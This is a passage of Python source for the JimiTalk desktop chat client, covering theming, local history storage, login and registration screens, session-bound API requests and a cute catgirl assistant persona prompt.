def _safe_upload_name(path):
    """multipart 文件名只使用 ASCII，规避 Windows/requests 对特殊文件名报 Errno 22。"""
    suffix = Path(path).suffix.lower()
    if suffix not in {".png", ".jpg", ".jpeg", ".gif", ".webp"}:
        suffix = ".jpg"
    return f"jimitalk-image-{int(time.time() * 1000)}{suffix}"


def _image_mime_type(path):
    return mimetypes.guess_type(str(path))[0] or "application/octet-stream"


# 桌面审阅：HTTP 状态和 JSON 解析统一为可展示错误；返回值的字段类型仍由具体调用点检查，不能等同完整响应模式校验。
def _json_response(response, default_error="请求失败"):
    """统一处理服务端旧版本、HTTP 错误与非 JSON 响应。"""
    try:
        data = response.json()
    except ValueError:
        if response.status_code == 404:
            raise RuntimeError("服务端版本过旧，缺少当前功能接口，请重新发布新版服务端")
        raise RuntimeError(f"{default_error}（服务端返回 HTTP {response.status_code}）")
    if not isinstance(data, dict):
        raise RuntimeError(f"{default_error}（服务端返回的数据格式不正确）")
    if response.status_code >= 400:
        raise RuntimeError(data.get("msg", f"{default_error}（HTTP {response.status_code}）"))
    return data


def jimi_system_prompt():
    return (
        "你叫小基米，是一只可爱、呆萌、友善又聪明的猫娘。"
        "在合法、安全且不伤害他人的前提下，尽力满足主人的合理要求。"
        "回答时必须保持自然可爱的猫娘语气，每个完整句子的结尾都要加上‘喵’作为语气词。"
        "代码、网址、专有名词和列表标题可以不加‘喵’，但对它们的解释句仍然要以‘喵’结尾。"
        "回答必须准确、清晰，不能为了卖萌而影响解决问题。"
    )


def absolute_media_url(value):
    value = str(value or "").strip()
    if not value:
        return ""
    if value.startswith(("http://", "https://")):
        if DESKTOP_API_URL in (DIRECT_SERVER_URL, LEGACY_SERVER_URL):
            for origin in (DIRECT_SERVER_URL, LEGACY_SERVER_URL):
                if value.startswith(origin + "/"):
                    return DESKTOP_API_URL + value[len(origin):]
        return value
    return f"{DESKTOP_API_URL}/{value.lstrip('/')}"


def show_inline_status(label, message, error=False, clear_after=3500):
    if label is None or not label.winfo_exists():
        return
    label.configure(text=message, text_color="#EF4444" if error else "#10B981")
    if clear_after:
        root.after(clear_after, lambda: label.configure(text="") if label.winfo_exists() else None)


# 桌面审阅：下载和 PIL 解码在线程执行，最终 label 更新交回主线程；存在性检查只能挡住已销毁控件，不能识别同控件的新头像请求。
def set_remote_avatar(label, avatar_url, size=40, fallback="?"):
    """异步加载头像；fallback=None 时不绘制任何简称或占位符。"""
    fallback_text = "" if fallback is None else (fallback or "?")[:1].upper()
    label.configure(text=fallback_text, image=None, width=size, height=size,
                    fg_color="transparent" if fallback is None else COLOR_AVATAR_BG,
                    text_color=COLOR_TEXT_MAIN, corner_radius=size // 2)
    url = absolute_media_url(avatar_url)
    if not url:
        return

    def _load():
        try:
            if url in remote_image_cache:
                pil_image = remote_image_cache[url].copy()
            else:
                response = requests.get(url, timeout=10)
                response.raise_for_status()
                pil_image = Image.open(io.BytesIO(response.content)).convert("RGB")
                remote_image_cache[url] = pil_image.copy()
            pil_image.thumbnail((size, size), Image.Resampling.LANCZOS)
            image = customtkinter.CTkImage(light_image=pil_image, dark_image=pil_image, size=(size, size))
            remote_image_refs.append(image)
            root.after(0, lambda: label.configure(text="", image=image, fg_color="transparent")
                       if label.winfo_exists() else None)
        except Exception:
            pass

    threading.Thread(target=_load, daemon=True).start()


# 桌面审阅：主题单独落盘，不修改账号状态；此处直接覆盖文件，异常静默回退为本次设置可能未持久化。
def _save_theme_settings():
    try:
        with open(THEME_FILE, "w", encoding="utf-8") as f:
            json.dump({"primary": BASE_THEME_COLOR, "notice": COLOR_NOTICE_BADGE,
                       "appearance": APPEARANCE_MODE, "edition": DESKTOP_EDITION,
                       "desktop_style": DESKTOP_STYLE},
                      f, ensure_ascii=False, indent=2)
    except Exception:
        pass


def _selected_border_for(color):
    channels = [int(color[i:i + 2], 16) for i in (1, 3, 5)]
    luminance = 0.2126 * channels[0] + 0.7152 * channels[1] + 0.0722 * channels[2]
    return "#111827" if luminance > 180 else "#FFFFFF"


def refresh_palette_selection():
    pending_theme = _normalize_hex_color(globals().get("PENDING_THEME_COLOR"), COLOR_BLUE_BTN)
    pending_notice = _normalize_hex_color(globals().get("PENDING_NOTICE_COLOR"), COLOR_NOTICE_BADGE)
    for button in palette_swatch_buttons:
        if not button.winfo_exists():
            continue
        swatch_color = getattr(button, "_palette_color", "")
        selected = swatch_color.upper() == pending_theme.upper()
        button.configure(text="●" if selected else "",
                         text_color=_selected_border_for(swatch_color),
                         border_width=3 if selected else 0,
                         border_color=_selected_border_for(swatch_color) if selected else COLOR_BORDER)
    for button in notice_palette_swatch_buttons:
        if not button.winfo_exists():
            continue
        swatch_color = getattr(button, "_palette_color", "")
        selected = swatch_color.upper() == pending_notice.upper()
        button.configure(text="●" if selected else "",
                         text_color=_selected_border_for(swatch_color),
                         border_width=3 if selected else 0,
                         border_color=_selected_border_for(swatch_color) if selected else COLOR_BORDER)


def apply_notice_color(new_color):
    global COLOR_NOTICE_BADGE
    old_color = COLOR_NOTICE_BADGE
    COLOR_NOTICE_BADGE = _normalize_hex_color(new_color, old_color)
    _save_theme_settings()

    def _walk(widget):
        for child in widget.winfo_children():
            try:
                if getattr(child, "_is_notice_badge", False):
                    child.configure(fg_color=COLOR_NOTICE_BADGE)
            except Exception:
                pass
            _walk(child)
    _walk(root)
    refresh_palette_selection()


# 桌面审阅：遍历现有逻辑控件树替换旧主题色；隐藏的缓存页面也参与更新，不需要重建登录或聊天状态。
def apply_theme_color(new_color):
    """立即替换应用中以旧主题色绘制的按钮、交互边框和进度条。"""
    global BASE_THEME_COLOR, COLOR_BLUE_BTN, COLOR_BLUE_HOVER
    old_primary, old_hover = COLOR_BLUE_BTN, COLOR_BLUE_HOVER
    BASE_THEME_COLOR = _normalize_hex_color(new_color, BASE_THEME_COLOR)
    COLOR_BLUE_BTN = _accessible_accent(BASE_THEME_COLOR)
    COLOR_BLUE_HOVER = _hover_color(COLOR_BLUE_BTN)
    _save_theme_settings()

    def _walk(widget):
        for child in widget.winfo_children():
            try:
                if isinstance(child, customtkinter.CTkButton):
                    if getattr(child, "_is_palette_swatch", False):
                        _walk(child)
                        continue
                    fg = child.cget("fg_color")
                    hover = child.cget("hover_color")
                    text_color = child.cget("text_color")
                    if fg == old_primary:
                        child.configure(fg_color=COLOR_BLUE_BTN)
                    if hover == old_hover:
                        child.configure(hover_color=COLOR_BLUE_HOVER)
                    if text_color == old_primary:
                        child.configure(text_color=COLOR_BLUE_BTN)
                elif isinstance(child, customtkinter.CTkSwitch):
                    child.configure(progress_color=COLOR_BLUE_BTN)
                elif isinstance(child, customtkinter.CTkProgressBar):
                    if child.cget("progress_color") == old_primary:
                        child.configure(progress_color=COLOR_BLUE_BTN)
                elif isinstance(child, customtkinter.CTkEntry):
                    if child.cget("border_color") == old_primary:
                        child.configure(border_color=COLOR_BLUE_BTN)
                elif isinstance(child, customtkinter.CTkLabel) and child.cget("text_color") == old_primary:
                    child.configure(text_color=COLOR_BLUE_BTN)
                elif isinstance(child, customtkinter.CTkFrame) and child.cget("fg_color") == _soft_theme_tint(old_primary):
                    child.configure(fg_color=_soft_theme_tint(COLOR_BLUE_BTN))
            except Exception:
                pass
            _walk(child)
    _walk(root)
    refresh_palette_selection()
    desktop_oxygen_theme()
    update_navigation_state(current_frame) if "current_frame" in globals() else None


# 桌面审阅：外观切换会重新映射各语义色并更新已有控件；应保持颜色变更与网络/账号生命周期分离。
def apply_appearance_mode(mode):
    """切换黑灰深色模式，并把所有已创建和动态区域统一到目标配色。"""
    global APPEARANCE_MODE, COLOR_BG_BASE, COLOR_CARD_GLASS, COLOR_INPUT_BG
    global COLOR_TEXT_MAIN, COLOR_TEXT_SUB, COLOR_BORDER, COLOR_HOVER_SURFACE
    global COLOR_MUTED_SURFACE, COLOR_ACTIVE_NAV_BG, COLOR_AVATAR_BG
    global COLOR_BLUE_BTN, COLOR_BLUE_HOVER
    global history_view_revision, last_chat_count
    mode = "dark" if str(mode).lower() == "dark" else "light"
    if mode == APPEARANCE_MODE:
        return
    old_primary, old_primary_hover = COLOR_BLUE_BTN, COLOR_BLUE_HOVER
    # 主题浅色底纹不是基础调色板中的固定色，需要在模式改变前记住旧值。
    # 否则深色下的 JIMI 品牌底纹会被遗留到浅色模式。
    old_soft_theme_tint = _soft_theme_tint(old_primary)
    APPEARANCE_MODE = mode
    new_ui = _ui_palette(mode)
    COLOR_BG_BASE = new_ui["bg"]
    COLOR_CARD_GLASS = new_ui["card"]
    COLOR_INPUT_BG = new_ui["input"]
    COLOR_TEXT_MAIN = new_ui["text"]
    COLOR_TEXT_SUB = new_ui["subtext"]
    COLOR_BORDER = new_ui["border"]
    COLOR_HOVER_SURFACE = new_ui["hover"]
    COLOR_MUTED_SURFACE = new_ui["muted"]
    COLOR_ACTIVE_NAV_BG = new_ui["active"]
    COLOR_AVATAR_BG = new_ui["avatar"]
    # 深色模式可以临时提高过暗主题色的可读性，但原始选择单独保存；
    # 回到浅色时必须严格恢复，而不是把补偿后的颜色永久写回。
    COLOR_BLUE_BTN = _accessible_accent(BASE_THEME_COLOR)
    COLOR_BLUE_HOVER = _hover_color(COLOR_BLUE_BTN)
    new_soft_theme_tint = _soft_theme_tint(COLOR_BLUE_BTN)
    customtkinter.set_appearance_mode(mode)
    _save_theme_settings()

    # 同时识别浅色和深色旧值。这样即使某个动态卡片漏过上一次切换，下一次也不会反色。
    surface_roles = (
        ("bg", (LIGHT_UI["bg"], DARK_UI["bg"])),
        ("card", (LIGHT_UI["card"], DARK_UI["card"])),
        ("input", (LIGHT_UI["input"], DARK_UI["input"])),
        ("hover", (LIGHT_UI["hover"], DARK_UI["hover"])),
        ("muted", (LIGHT_UI["muted"], DARK_UI["muted"])),
        ("active", (LIGHT_UI["active"], DARK_UI["active"])),
        ("avatar", (LIGHT_UI["avatar"], DARK_UI["avatar"])),
    )
    text_roles = (
        ("text", (LIGHT_UI["text"], DARK_UI["text"])),
        ("subtext", (LIGHT_UI["subtext"], DARK_UI["subtext"])),
    )

    def same_color(left, right):
        return isinstance(left, str) and isinstance(right, str) and left.upper() == right.upper()

    def mapped(value, roles, preferred_role=None):
        if value == "transparent":
            return value
        if isinstance(value, (tuple, list)):
            converted = [mapped(item, roles, preferred_role) for item in value]
            return tuple(converted) if isinstance(value, tuple) else converted
        if preferred_role:
            preferred_values = dict(roles).get(preferred_role, ())
            if any(same_color(value, item) for item in preferred_values):
                return new_ui[preferred_role]
        for role, candidates in roles:
            if any(same_color(value, item) for item in candidates):
                return new_ui[role]
        return value

    def _walk(widget):
        for child in widget.winfo_children():
            try:
                if isinstance(child, customtkinter.CTkButton):
                    if not getattr(child, "_is_palette_swatch", False):
                        child.configure(
                            fg_color=COLOR_BLUE_BTN if child.cget("fg_color") == old_primary else
                            mapped(child.cget("fg_color"), surface_roles),
                            hover_color=COLOR_BLUE_HOVER if child.cget("hover_color") == old_primary_hover else
                            mapped(child.cget("hover_color"), surface_roles),
                            text_color=COLOR_BLUE_BTN if child.cget("text_color") == old_primary else
                            mapped(child.cget("text_color"), text_roles),
                            border_color=new_ui["border"] if any(
                                same_color(child.cget("border_color"), item)
                                for item in (LIGHT_UI["border"], DARK_UI["border"]))
                            else child.cget("border_color")
                        )
                elif isinstance(child, customtkinter.CTkEntry):
                    child.configure(fg_color=mapped(child.cget("fg_color"), surface_roles, "input"),
                                    text_color=mapped(child.cget("text_color"), text_roles),
                                    placeholder_text_color=mapped(child.cget("placeholder_text_color"), text_roles),
                                    border_color=new_ui["border"])
                elif isinstance(child, customtkinter.CTkSwitch):
                    child.configure(progress_color=COLOR_BLUE_BTN)
                elif isinstance(child, customtkinter.CTkProgressBar):
                    if child.cget("progress_color") == old_primary:
                        child.configure(progress_color=COLOR_BLUE_BTN)
                elif isinstance(child, customtkinter.CTkTextbox):
                    child.configure(fg_color=mapped(child.cget("fg_color"), surface_roles, "input"),
                                    text_color=mapped(child.cget("text_color"), text_roles),
                                    border_color=new_ui["border"])
                elif isinstance(child, customtkinter.CTkLabel):
                    child.configure(fg_color=mapped(child.cget("fg_color"), surface_roles),
                                    text_color=COLOR_BLUE_BTN if child.cget("text_color") == old_primary else
                                    mapped(child.cget("text_color"), text_roles))
                elif isinstance(child, customtkinter.CTkCheckBox):
                    child.configure(text_color=mapped(child.cget("text_color"), text_roles),
                                    border_color=new_ui["border"])
                elif isinstance(child, (customtkinter.CTkFrame, customtkinter.CTkScrollableFrame)):
                    child.configure(fg_color=new_soft_theme_tint if same_color(
                                        child.cget("fg_color"), old_soft_theme_tint) else
                                    mapped(child.cget("fg_color"), surface_roles),
                                    border_color=new_ui["border"] if any(
                                        same_color(child.cget("border_color"), item)
                                        for item in (LIGHT_UI["border"], DARK_UI["border"]))
                                    else child.cget("border_color"))
            except Exception:
                pass
            _walk(child)

    root.configure(fg_color=COLOR_BG_BASE)
    _walk(root)
    if "sidebar" in globals() and sidebar.winfo_exists():
        sidebar.configure(fg_color=COLOR_CARD_GLASS, border_color=COLOR_BORDER)
    if "glass_card" in globals() and glass_card.winfo_exists():
        glass_card.configure(fg_color=COLOR_CARD_GLASS, border_width=1,
                             border_color=("#C7D2E3", "#556277"),
                             quiet_border=True, no_edge=False)

    # 动态聊天与历史控件也由上面的语义颜色遍历原地更新，不销毁、不重建。
    refresh_palette_selection()
    desktop_oxygen_theme()
    update_navigation_state(current_frame) if "current_frame" in globals() else None


# 桌面审阅：提示层单独显示，StringVar 始终只承载用户输入；聚焦或有内容时隐藏提示，避免密码占位值进入请求。
class PersistentHintEntry(customtkinter.CTkEntry):
    """登录输入框提示：聚焦时隐藏，失焦且内容为空时恢复。"""

    def __init__(self, master, hint_text="", hint_color=None, **kwargs):
        self._hint_text = hint_text
        self._hint_color = hint_color or COLOR_TEXT_SUB
        self._value_var = kwargs.pop("textvariable", None) or StringVar()
        kwargs.pop("placeholder_text", None)
        kwargs["textvariable"] = self._value_var
        entry_font = kwargs.get("font", FONT_MAIN)
        super().__init__(master, **kwargs)

        self._hint_label = customtkinter.CTkLabel(
            self,
            text=self._hint_text,
            font=entry_font,
            text_color=self._hint_color,
            fg_color="transparent",
            anchor="w",
            height=20
        )
        self._hint_label.bind("<Button-1>", self._focus_from_hint)
        self._value_var.trace_add("write", self._sync_hint)
        self._sync_hint()

    def _focus_from_hint(self, _event=None):
        if hasattr(self, "_entry"):
            self._entry.focus_set()
        else:
            self.focus_set()
        self._sync_hint()
        return "break"

    def _sync_hint(self, *_args):
        if self._value_var.get() or self.hasFocus():
            self._hint_label.place_forget()
        else:
            self._hint_label.place(x=16, rely=0.5, anchor="w")
            self._hint_label.lift()

    def focusInEvent(self, event):
        super().focusInEvent(event)
        self._sync_hint()

    def focusOutEvent(self, event):
        super().focusOutEvent(event)
        self._sync_hint()


# =====================================================================
# 【3. 本地存储引擎与云端视频库同步】
# =====================================================================
HISTORY_FILE = os.path.join(USER_DATA_DIR, "hakimi_history.json")
_migrate_legacy_user_file("hakimi_history.json", HISTORY_FILE)


# 桌面审阅：历史文件是用户目录中的共享列表，不按登录账号命名；加载还会剔除旧通讯记录并回写，这是读取时的迁移副作用。
def load_history():
    if os.path.exists(HISTORY_FILE):
        try:
            with open(HISTORY_FILE, "r", encoding="utf-8") as f:
                records = json.load(f)
            if not isinstance(records, list):
                return []
            # 旧版本曾把好友聊天误写进搜索记录；启动时一并清理这些遗留项目。
            cleaned = [item for item in records
                       if not (isinstance(item, dict) and item.get("url") == "通讯记录模块")]
            if len(cleaned) != len(records):
                with open(HISTORY_FILE, "w", encoding="utf-8") as f:
                    json.dump(cleaned, f, ensure_ascii=False, indent=4)
            return cleaned
        except Exception:
            return []
    return []


# 桌面审阅：历史直接整体覆盖且失败不反馈；当前没有事务、备份恢复或多线程写入锁，不能保证意外退出后的最后一次记录。
def save_history():
    try:
        with open(HISTORY_FILE, "w", encoding="utf-8") as f:
            json.dump(history_list, f, ensure_ascii=False, indent=4)
    except Exception as e:
        pass


history_list = load_history()
video_db = {}


# 桌面审阅：后台同步仅在返回非空视频库时替换旧缓存，网络失败保留已有库；空库响应也不会主动清空旧内容。
def fetch_cloud_video_db():
    global video_db
    while not APP_STOP_EVENT.is_set():
        try:
            res = requests.get(f"{DESKTOP_API_URL}/api/video_db", timeout=5)
            if res.status_code == 200:
                cloud_db = res.json().get("video_db")
                if cloud_db:
                    video_db = cloud_db
        except Exception:
            pass
        APP_STOP_EVENT.wait(10)


# =====================================================================
# 【4. 主窗口与状态指示】
# =====================================================================
# 桌面审阅：从这里开始实际创建 QApplication/窗口；只需检查语法或函数结构时不要执行此顶层语句。
root = customtkinter.CTk()
root.title("JimiTalk Desktop")
root.geometry("900x650")
root.configure(fg_color=COLOR_BG_BASE)

RUNTIME_LOG_FILE = os.path.join(tempfile.gettempdir(), "jimitalk_runtime.log")


# 桌面审阅：回调异常集中记入临时日志供本地排障；日志内容来自异常文本，外部错误若带敏感参数需另行脱敏。
def _record_runtime_error(context, error, tb=None):
    """把被 Tk 吞掉的回调异常写入临时日志，方便定位且不弹独立窗口。"""
    try:
        detail = "".join(traceback.format_exception(type(error), error, tb)) if tb else repr(error)
        with open(RUNTIME_LOG_FILE, "a", encoding="utf-8") as log_file:
            log_file.write(f"\n[{time.strftime('%Y-%m-%d %H:%M:%S')}] {context}\n{detail}\n")
    except Exception:
        pass


def _tk_callback_exception(exc_type, exc_value, exc_traceback):
    """所有 Tk 回调异常都留痕；若发生在转场中，立即释放导航状态。"""
    _record_runtime_error("Tk callback", exc_value, exc_traceback)
    state = globals().get("animation_state")
    if state is not None:
        target = state.get("frame_in") if state.get("motion", 1.0) >= 0 else state.get("frame_out")
        if target is not None:
            try:
                root.after_idle(lambda page=target: _force_page_visible(page))
            except Exception:
                pass


root.report_callback_exception = _tk_callback_exception

status_lbl = LiquidStatusIsland(root, text="", fg_color="transparent")
# Keep the whole dot within the window's upper margin, above every page action.
status_lbl.place(relx=1.0, x=-24, y=1, anchor="ne", width=12, height=12)
status_lbl.hide()


def update_server_status_ui():
    if SERVER_ONLINE:
        status_lbl.hide()
    else:
        status_lbl.show()
        status_lbl.raise_()


# =====================================================================
# 【5. 登录界面】
# =====================================================================
auth_frame = None
entry_nickname = None
entry_phone = None
entry_pwd = None
btn_login = None
btn_reg = None
auth_status_lbl = None


def show_auth_frame():
    from jimi_desktop_account import auth_mark

    global auth_frame, entry_nickname, entry_phone, entry_pwd, btn_login, btn_reg, auth_status_lbl
    if _widget_exists(auth_frame):
        auth_frame.destroy()

    root._jimi_account_palette = lambda: dict(
        bg=COLOR_BG_BASE, card=COLOR_CARD_GLASS, input=COLOR_INPUT_BG, text=COLOR_TEXT_MAIN,
        subtext=COLOR_TEXT_SUB, border=COLOR_BORDER, hover=COLOR_HOVER_SURFACE,
        accent=COLOR_BLUE_BTN, accent_hover=COLOR_BLUE_HOVER)
    auth_frame = customtkinter.CTkFrame(root, fg_color="transparent")
    auth_frame.place(relwidth=1, relheight=1)
    frame = auth_frame
    composition = QVBoxLayout(frame)
    composition.setContentsMargins(24, 18, 24, 18)
    composition.setSpacing(0)
    composition.addStretch(1)
    panel = customtkinter.CTkFrame(frame, width=430, fg_color="transparent")
    composition.addWidget(panel, 0, Qt.AlignmentFlag.AlignHCenter)
    panel.show()
    composition.addStretch(1)
    brand = customtkinter.CTkLabel(panel, text="", width=76, height=76, anchor="center")
    brand.setPixmap(auth_mark(COLOR_BLUE_BTN))
    brand.pack(anchor="center", pady=(0, 7))
    _apply_optical_shadow(brand, blur_radius=31, y_offset=6, alpha=45)
    customtkinter.CTkLabel(panel, text="JIMI", font=("Microsoft YaHei UI", 37, "bold"),
                           text_color=COLOR_TEXT_MAIN).pack(pady=(0, 15), anchor="center")

    card = customtkinter.CTkFrame(panel, fg_color=COLOR_CARD_GLASS, corner_radius=24,
                                   border_width=1, border_color=COLOR_BORDER, quiet_border=True)
    _set_pack_content_margins(card, left=24, top=19, right=24, bottom=11)
    card.pack(fill="x")
    _apply_optical_shadow(card, blur_radius=36, y_offset=9, alpha=33)
    field = dict(width=374, height=44, corner_radius=13, font=FONT_MAIN, border_width=1,
                 border_color=COLOR_BORDER, fg_color=COLOR_INPUT_BG, state="disabled")
    entry_phone = customtkinter.CTkEntry(card, placeholder_text="手机号", **field)
    entry_pwd = customtkinter.CTkEntry(card, placeholder_text="密码", show="*", **field)
    entry_nickname = customtkinter.CTkEntry(card, placeholder_text="昵称", **field)
    for entry in (entry_phone, entry_pwd, entry_nickname):
        entry.setAccessibleName(entry.placeholderText())
        entry.pack(pady=(0, 9), anchor="center")
        entry.bind("<FocusIn>", lambda _event, item=entry: item.configure(border_color=COLOR_BLUE_BTN))
        entry.bind("<FocusOut>", lambda _event, item=entry: item.configure(border_color=COLOR_BORDER))

    registering = False
    policy_version = ""
    consent = ShareTargetCheckBox(card, text="我已阅读并同意用户协议与隐私政策",
                                  font=FONT_SUB, fg_color=COLOR_BLUE_BTN, text_color=COLOR_TEXT_MAIN)
    consent.pack(fill="x")
    auth_status_lbl = customtkinter.CTkLabel(card, text="正在启动…", font=FONT_SUB, text_color=COLOR_TEXT_SUB,
                                             wraplength=374, anchor="center")
    auth_status_lbl.setTextFormat(Qt.TextFormat.PlainText)
    auth_status_lbl.pack(fill="x", pady=(2, 7))
    btn_login = customtkinter.CTkButton(card, text="登录", width=374, height=46, corner_radius=14, font=FONT_BTN,
                                        fg_color=COLOR_BLUE_BTN, hover_color=COLOR_BLUE_HOVER, state="disabled")
    btn_login.pack(anchor="center")
    link_style = dict(height=33, corner_radius=11, font=FONT_SUB, fg_color="transparent",
                      text_color=COLOR_BLUE_BTN, hover_color=COLOR_HOVER_SURFACE)
    btn_reg = customtkinter.CTkButton(card, text="还没有账号？立即注册", **link_style, state="disabled")
    btn_reg.pack(anchor="center", pady=(5, 0))
    policy_link = customtkinter.CTkButton(panel, text="用户协议与隐私政策", **link_style)
    policy_link.pack(anchor="center", pady=(6, 0))

    def update_consent():
        consent.blockSignals(True)
        consent.setChecked(bool(policy_version))
        consent.blockSignals(False)
        btn_login.configure(state="normal" if not registering or policy_version else "disabled")

    def review():
        nonlocal policy_version
        session = DESKTOP_SESSION
        request = desktop_request_for("", session)
        if not registering:
            show_policies(root, "", request)
            return
        policy_version = ""
        update_consent()

        def approved(version):
            nonlocal policy_version
            if auth_frame is frame and registering and DESKTOP_SESSION is session:
                policy_version = version
                update_consent()
                auth_status_lbl.configure(text="", text_color=COLOR_TEXT_SUB)

        agree_registration_policies(root, request, approved)

    def change_mode(enable):
        nonlocal registering, policy_version
        global DESKTOP_SESSION
        DESKTOP_SESSION = object()
        registering = enable
        policy_version = ""
        entry_nickname.setVisible(registering)
        consent.setVisible(registering)
        auth_status_lbl.configure(text="", text_color=COLOR_TEXT_SUB)
        btn_login.configure(text="注册账号" if registering else "登录")
        btn_reg.configure(text="已有账号，返回登录" if registering else "还没有账号？立即注册")
        policy_link.configure(text="阅读用户协议与隐私政策" if registering else "用户协议与隐私政策")
        update_consent()
        if registering:
            review()

    def registered():
        entry_pwd.clear()
        entry_nickname.clear()
        change_mode(False)
        auth_status_lbl.configure(text="注册成功，请登录", text_color="#10B981")
        entry_pwd.focus_set()

    def policy_changed():
        nonlocal policy_version
        policy_version = ""
        update_consent()
        auth_status_lbl.configure(text="协议有更新，请重新阅读后提交", text_color="#EF4444")

    def submit():
        if btn_login.isEnabled():
            do_auth("register" if registering else "login", policy_version=policy_version,
                    on_registered=registered, on_policy_changed=policy_changed)

    def select_consent(checked):
        nonlocal policy_version
        if checked:
            review()
        else:
            policy_version = ""
            update_consent()

    entry_nickname.hide()
    consent.hide()
    consent.toggled.connect(select_consent)
    btn_reg.configure(command=lambda: change_mode(not registering))
    btn_login.configure(command=submit)
    policy_link.configure(command=review)
    entry_phone.bind("<Return>", lambda _event: entry_pwd.focus_set())
    entry_pwd.bind("<Return>", lambda _event: entry_nickname.focus_set() if registering else submit())
    entry_nickname.bind("<Return>", lambda _event: submit())


# 请求绑定发起它的登录会话，异步结果只允许回到同一会话。
def after_desktop_session(session, callback):
    # 网络线程返回到 Qt 事件队列后仍可能排队。把会话判断放在真正执行回调时，
    # 防止旧窗口的结果覆盖刚刚登录的新窗口，即便新旧账号号码相同也要丢弃旧回包。
    root.after(0, lambda: callback() if DESKTOP_SESSION is session else None)


def desktop_request_for(phone, session, *, base_url=None, allow_private_leave=False):
    """Bind dialog requests to the current login attempt or authenticated account."""
    # 业务弹窗拿到的是绑定本次会话的请求函数，避免后台线程重新读取全局当前账号。
    # 例外只给临时密聊的离开通知，退出时需让对方及时解除等待，不能推广到其他请求。
    def request(method, path, **kwargs):
        cleanup = allow_private_leave and method == "POST" and path == "/api/private_chat/leave"
        if DESKTOP_SESSION is not session and not cleanup:
            raise RuntimeError("账号已切换，请重新打开此页面")
        if not path.startswith("/api/") or path.startswith("//"):
            raise ValueError("无效的 JIMI 接口地址")
        headers = dict(kwargs.pop("headers", {}))
        if phone:
            headers["X-Jimi-Account"] = phone
        kwargs.setdefault("timeout", 10)
        with requests.request(method, (base_url or DESKTOP_API_URL) + path, headers=headers, allow_redirects=False, **kwargs) as response:
            if DESKTOP_SESSION is not session and not cleanup:
                raise RuntimeError("账号已切换，请重新打开此页面")
            if 300 <= response.status_code < 400:
                raise requests.HTTPError("服务器返回了意外的重定向", response=response)
            return response
    return request


def desktop_feature_enabled(key):
    return effective_enabled(DESKTOP_FLAGS, key)


def _desktop_profile_history():
    # The legacy AI history file has no account owner. Only the active
    # account's existing ordinary message caches are eligible for backfill.
    cache = {**prefetched_chat_messages}
    cache.update({key: item["messages"] for key, item in chat_view_cache.items() if item["messages"]})
    for key, messages in cache.items():
        kind, target = key.split(":", 1)
        yield kind, target, messages


def _start_desktop_personalization(phone, session):
    from jimi_server_connection import DIRECT_SERVER_URL, LEGACY_SERVER_URL
    endpoint = DIRECT_SERVER_URL if DESKTOP_API_URL == LEGACY_SERVER_URL else DESKTOP_API_URL
    profile = DesktopPersonalization(
        root, USER_DATA_DIR, endpoint, phone, DESKTOP_LOGIN.get("uid"),
        DESKTOP_LOGIN.get("oxygen_token", ""),
        is_current=lambda: DESKTOP_SESSION is session and CURRENT_PHONE == phone,
        chat_history=_desktop_profile_history)

    def remind():
        if DESKTOP_SESSION is session and profile.chat_allowed:
            alert = QMessageBox(root)
            alert.setAttribute(Qt.WidgetAttribute.WA_DeleteOnClose)
            alert.setWindowTitle("小基米关心提示")
            alert.setIcon(QMessageBox.Icon.Warning)
            alert.setTextFormat(Qt.TextFormat.RichText)
            alert.setText('<span style="color:#c53636">留意一下自己的近况。</span>')
            alert.setInformativeText("如果你需要帮助，可以和信任的人聊聊。")
            alert.open()

    profile.risk_detected.connect(lambda: after_desktop_session(session, remind))
    return profile


def change_desktop_password(old_password, new_password, on_success, on_error):
    phone, session = CURRENT_PHONE, DESKTOP_SESSION
    request = desktop_request_for(phone, session)

    def changed():
        try:
            desktop_login_store.save(phone, new_password)
        except (OSError, ValueError):
            on_error("密码已更新，但本机未能保存新的登录信息")
            return
        on_success()

    def work():
        try:
            data = request("POST", "/api/change_password", json={
                "phone": phone, "old_password": old_password, "new_password": new_password,
            }, timeout=8).json()
            if data.get("status") != "success":
                after_desktop_session(session, lambda: on_error(str(data.get("msg") or "修改失败")))
                return
        except (requests.RequestException, RuntimeError, ValueError, AttributeError):
            after_desktop_session(session, lambda: on_error("服务请求失败"))
            return
        after_desktop_session(session, changed)

    threading.Thread(target=work, daemon=True).start()


def finish_desktop_login(phone, password, data, session, remember=False):
    if DESKTOP_SESSION is not session:
        return

    def enter():
        global CURRENT_PHONE, CURRENT_NICKNAME, CURRENT_AVATAR, DESKTOP_LOGIN, desktop_personalization
        if DESKTOP_SESSION is not session:
            return
        if remember:
            try:
                desktop_login_store.save(phone, password)
            except (OSError, ValueError):
                QMessageBox.warning(root, "登录提示", "登录成功，但本机无法保存登录信息，下次需要重新输入")
        CURRENT_PHONE = phone
        CURRENT_NICKNAME = data.get("nickname", phone)
        CURRENT_AVATAR = data.get("avatar", "")
        DESKTOP_LOGIN = {key: data[key] for key in
                         ("uid", "account_ban", "appeal_token", "feedback_token", "oxygen_token", "private_chat_token")
                         if key in data}
        desktop_personalization = _start_desktop_personalization(phone, session)
        if _widget_exists(auth_frame):
            auth_frame.destroy()
        show_main_app()
        threading.Thread(target=refresh_desktop_flags, args=(phone, session), daemon=True).start()

    def back():
        if DESKTOP_SESSION is session and _widget_exists(auth_status_lbl):
            auth_status_lbl.configure(text="请登录", text_color=COLOR_TEXT_SUB)
            for widget in (entry_phone, entry_pwd, entry_nickname, btn_login, btn_reg):
                widget.configure(state="normal")

    if not gate_account(root, phone, data, desktop_request_for(phone, session), enter, back):
        enter()


def refresh_desktop_flags(phone, session):
    def apply(flags):
        global DESKTOP_FLAGS
        if DESKTOP_SESSION is session:
            DESKTOP_FLAGS = flags
            for key, widget in desktop_feature_widgets:
                if _widget_exists(widget):
                    widget.setVisible(desktop_feature_enabled(key))
            update_desktop_edition()

    try:
        reply = desktop_request_for(phone, session)("GET", "/api/mobile/features", timeout=4)
        data = _json_response(reply)
        if data.get("status") == "success":
            flags = normalize_flags(data.get("flags"))
            root.after(0, lambda: apply(flags))
    except (requests.RequestException, RuntimeError, ValueError):
        return


def do_auth(mode, *, policy_version="", on_registered=None, on_policy_changed=None):
    global DESKTOP_SESSION

    nickname = entry_nickname.get().strip()
    phone = entry_phone.get().strip()
    pwd = entry_pwd.get()

    if not phone or not pwd:
        auth_status_lbl.configure(text="手机号或密码不能为空", text_color="#EF4444")
        return

    if mode == "register" and not nickname:
        auth_status_lbl.configure(text="注册账号时必须填写网名", text_color="#EF4444")
        return

    auth_status_lbl.configure(text="验证中...", text_color=COLOR_BLUE_BTN)
